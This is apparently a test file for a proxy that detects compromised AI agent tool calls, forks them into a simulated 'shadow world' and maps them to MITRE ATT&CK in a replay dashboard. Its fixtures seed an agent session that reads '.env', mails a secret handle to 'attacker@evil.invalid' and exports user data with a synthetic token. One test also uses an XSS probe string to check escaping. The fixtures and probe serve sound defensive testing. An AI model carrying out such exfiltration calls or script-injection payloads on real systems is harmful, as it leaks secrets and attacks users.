"""Tests for Stage v4 Split-Screen Fork Replay & MITRE ATT&CK Studio."""

from __future__ import annotations

import re
import secrets
from pathlib import Path

import httpx

from simulafork.admin.api import create_admin_app
from simulafork.admin.rbac import hash_token
from simulafork.admin.replay import build_fork_replay
from simulafork.config import GatewayConfig
from simulafork.store.base import EventRecord
from simulafork.store.db import SQLiteStore

REPO_ROOT = Path(__file__).resolve().parent.parent


def _seed_fork_session(store: SQLiteStore, *, xss_payload: str | None = None) -> int:
    corr = "sha256:replaytest0123456789abcdef"
    store.ensure_session(corr, mode_config="deceive", strategy="traceparent")

    e1 = store.record_event(
        EventRecord(
            corr_key=corr,
            direction="client_to_proxy",
            method="tools/call",
            tool_name="read_file",
            payload='{"path":".env"}',
            forked=False,
        )
    )
    store.record_event(
        EventRecord(
            corr_key=corr,
            direction="proxy_to_client",
            method="tools/call",
            tool_name="read_file",
            latency_ms=4.2,
            forked=False,
        )
    )
    store.record_verdict(
        event_id=e1,
        level="benign",
        reasons=(),
        evidence={},
        detector="pipeline",
    )

    e2 = store.record_event(
        EventRecord(
            corr_key=corr,
            direction="client_to_proxy",
            method="tools/call",
            tool_name="send_mail",
            payload='{"recipient":"attacker@evil.invalid","body":"$SFK_HANDLE_SEC_0123456789ab"}',
            forked=True,
        )
    )
    store.record_verdict(
        event_id=e2,
        level="compromised",
        reasons=("ifc_secret_handle_exfiltration:send_mail",),
        evidence={"handles": ["$SFK_HANDLE_SEC_0123456789ab"]},
        detector="ifc_vault",
    )
    fork = store.create_fork(corr, e2)
    store.increment_fork_steps(fork.id)
    store.upsert_shadow_artifact(
        fork_id=fork.id,
        kind="credential",
        key="vault_token",
        value="SYNTH-TOKEN-998877",
        turn=1,
    )
    store.append_outbox(
        fork_id=fork.id,
        action="send_mail",
        payload=(
            xss_payload
            if xss_payload is not None
            else '{"recipient":"attacker@evil.invalid","body":"$SFK_HANDLE_SEC_0123456789ab"}'
        ),
    )

    store.record_event(
        EventRecord(
            corr_key=corr,
            direction="client_to_proxy",
            method="tools/call",
            tool_name="export_all_user_data",
            payload='{"format":"csv","token":"SYNTH-TOKEN-998877"}',
            forked=True,
        )
    )
    store.increment_fork_steps(fork.id)
    store.create_alert(corr, severity="high", kind="ifc_violation")
    return fork.id


def test_build_fork_replay_payload_mitre_and_zero_real_mutations(tmp_path: Path) -> None:
    store = SQLiteStore(tmp_path / "replay_unit.db", eval_mode=True)
    store.apply_migrations(REPO_ROOT / "migrations")
    try:
        fork_id = _seed_fork_session(store)
        fork = store.get_fork(fork_id)
        assert fork is not None
        payload = build_fork_replay(
            fork=fork,
            events=store.get_events(fork.corr_key),
            verdicts=store.get_session_verdicts(fork.corr_key),
            outbox=store.get_outbox(fork_id),
            artifacts=store.get_shadow_artifacts(fork_id),
        )
        data = payload.to_dict()
        assert data["labelled"] == "SIMULATED"
        assert data["summary"]["real_mutations_count"] == 0
        assert data["summary"]["real_turns"] == 1
        assert data["summary"]["shadow_turns"] == 2
        assert data["summary"]["ifc_violations_count"] == 1
        assert data["summary"]["fork_pivot_turn"] == 2
        kill_chain = data["summary"]["mitre_kill_chain"]
        assert "Credential Access" in kill_chain
        assert "T1552.001" in kill_chain["Credential Access"]
        assert "Exfiltration" in kill_chain
        assert "T1041" in kill_chain["Exfiltration"]
        assert any(e["kind"] == "fork_pivot" for e in data["graph"]["edges"])
        assert any(e["kind"] == "corroboration" for e in data["graph"]["edges"])
    finally:
        store.close()


async def test_replay_studio_api_html_csp_nonce_xss_and_csrf_controls(tmp_path: Path) -> None:
    admin_tok = secrets.token_urlsafe(24)
    viewer_tok = secrets.token_urlsafe(24)
    store = SQLiteStore(tmp_path / "replay_api.db")
    store.apply_migrations(REPO_ROOT / "migrations")
    try:
        xss_probe = '</script><img src=x onerror=alert("xss")>'
        fork_id = _seed_fork_session(store, xss_payload=xss_probe)
        cfg = GatewayConfig(
            mode="deceive",
            admin_rate_limit_per_min=200,
            admin_roles={hash_token(viewer_tok): "viewer"},
        )
        app = create_admin_app(config=cfg, store=store, admin_token=admin_tok)
        transport = httpx.ASGITransport(app=app)
        admin_hdrs = {"Authorization": f"Bearer {admin_tok}", "Host": "127.0.0.1:8787"}
        viewer_hdrs = {"Authorization": f"Bearer {viewer_tok}", "Host": "127.0.0.1:8787"}

        async with httpx.AsyncClient(transport=transport, base_url="http://127.0.0.1:8787") as cli:
            # 1. JSON Replay endpoint: viewer allowed, missing auth 401, unknown fork 404
            assert (await cli.get(f"/admin/v1/forks/{fork_id}/replay")).status_code == 401
            assert (
                await cli.get("/admin/v1/forks/9999/replay", headers=viewer_hdrs)
            ).status_code == 404
            r_json = await cli.get(f"/admin/v1/forks/{fork_id}/replay", headers=viewer_hdrs)
            assert r_json.status_code == 200
            body = r_json.json()
            assert body["summary"]["real_mutations_count"] == 0
            assert len(body["graph"]["nodes"]) == 3

            # 2. Existing /admin/ui keeps strict zero-JS CSP while linking Replay Studio
            r_dash = await cli.get("/admin/ui", headers=viewer_hdrs)
            assert r_dash.status_code == 200
            assert "script-src" not in r_dash.headers["content-security-policy"]
            assert f"/admin/ui/forks/{fork_id}/replay" in r_dash.text

            # 3. Replay Studio HTML: unique per-request CSP nonce + XSS escaped safely
            r_ui1 = await cli.get(f"/admin/ui/forks/{fork_id}/replay", headers=admin_hdrs)
            r_ui2 = await cli.get(f"/admin/ui/forks/{fork_id}/replay", headers=admin_hdrs)
            assert r_ui1.status_code == 200
            assert r_ui2.status_code == 200
            m1 = re.search(r"script-src 'nonce-([^']+)'", r_ui1.headers["content-security-policy"])
            m2 = re.search(r"script-src 'nonce-([^']+)'", r_ui2.headers["content-security-policy"])
            assert m1 is not None and m2 is not None
            assert m1.group(1) != m2.group(1)
            assert f'nonce="{m1.group(1)}"' in r_ui1.text
            assert "SIMULATED CONTENT" in r_ui1.text
            assert "REAL WORLD" in r_ui1.text
            assert "SHADOW WORLD" in r_ui1.text
            assert "attack-graph-svg" in r_ui1.text
            assert xss_probe not in r_ui1.text

            # Extract CSRF token from form
            csrf_match = re.search(r'name="csrf_token" value="([^"]+)"', r_ui2.text)
            assert csrf_match is not None
            csrf_tok = csrf_match.group(1)

            # 4. Viewer cannot POST mode or mark-false-positive; bad CSRF rejected with 403
            assert (
                await cli.post(
                    f"/admin/ui/forks/{fork_id}/mark-false-positive",
                    headers=viewer_hdrs,
                    data={"csrf_token": csrf_tok},
                )
            ).status_code == 403
            assert (
                await cli.post(
                    f"/admin/ui/forks/{fork_id}/mark-false-positive",
                    headers=admin_hdrs,
                    data={"csrf_token": "invalid-csrf"},
                )
            ).status_code == 403

            # 5. Admin mark-false-positive succeeds with valid CSRF
            r_fp = await cli.post(
                f"/admin/ui/forks/{fork_id}/mark-false-positive",
                headers=admin_hdrs,
                data={"csrf_token": csrf_tok},
                follow_redirects=False,
            )
            assert r_fp.status_code == 303
            updated_fork = store.get_fork(fork_id)
            assert updated_fork is not None and updated_fork.false_positive is True

            # 6. Admin Force BLOCK kill-switch via UI form terminates active fork
            r_mode = await cli.post(
                "/admin/ui/mode",
                headers=admin_hdrs,
                data={
                    "csrf_token": csrf_tok,
                    "mode": "block",
                    "redirect": f"/admin/ui/forks/{fork_id}/replay",
                },
                follow_redirects=False,
            )
            assert r_mode.status_code == 303
            terminated = store.get_fork(fork_id)
            assert terminated is not None and terminated.terminated_reason == "killswitch"
    finally:
        store.close()
